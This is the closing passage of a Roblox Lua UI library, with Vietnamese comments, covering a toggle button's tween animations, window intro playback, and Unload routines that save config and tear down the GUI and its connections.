			TweenS(toggle, T, Enum.EasingStyle.Quart, Enum.EasingDirection.InOut, {
				Position = UDim2.fromOffset(home.X, home.Y),
			})
			TweenS(toggleScale, T * 0.45, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Scale = 0.85 })
			task.delay(T * 0.45, function()
				if toggle.Parent and not Library._exiting then
					TweenS(toggleScale, T * 0.55, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Scale = 1 })
				end
			end)
			task.wait(T + 0.05)
			if Dead() then flow.Locked = false return end

			-- ha canh: tra lai AnchorPoint / Position goc de keo-tha van chay nhu cu
			toggle.AnchorPoint = homeAnchor
			toggle.Position = homePos
			pcall(function() toggle.Interactable = true end)
			RunService.Heartbeat:Wait() -- cho AbsolutePosition cap nhat roi moi ripple
			if Dead() then flow.Locked = false return end
			flow:_Pulse(1.2)
			flow:_Ripple()
			flow.Locked = false
		end)
	end

	if autoHide then
		task.defer(function() Window:PlayIntro() end)
	end

	table.insert(Library, Window)
	return Window
end

-- Unload(): chay hieu ung thoat roi xoa UI. Unload(true): xoa ngay, khong hieu ung
function Library:Unload(instant)
	if self.Unloaded or self._exiting then return end
	if SavePending then self:SaveConfig() end
	local W = self[1]
	if instant or not W or not W.PlayExit or not Gui or not Gui.Parent or not W.Main or not W.Main.Parent then
		return self:_FinalUnload()
	end
	self._exiting = true
	local ok = pcall(function()
		W:PlayExit(function() Library:_FinalUnload() end)
	end)
	if not ok then self:_FinalUnload() end
end

function Library:_FinalUnload()
	if self.Unloaded then return end
	if SavePending then self:SaveConfig() end
	self._exiting = false
	self.Unloaded = true
	pcall(function()
		local lighting = game:GetService("Lighting")
		local blur = lighting:FindFirstChild("TopiLiquidGlassBlur")
		if blur then blur:Destroy() end
	end)
	for _, c in ipairs(Connections) do pcall(function() c:Disconnect() end) end
	table.clear(Registry)
	if Gui then SafeDestroy(Gui) end
	for i = #self, 1, -1 do
		self[i] = nil
	end
end

return Library
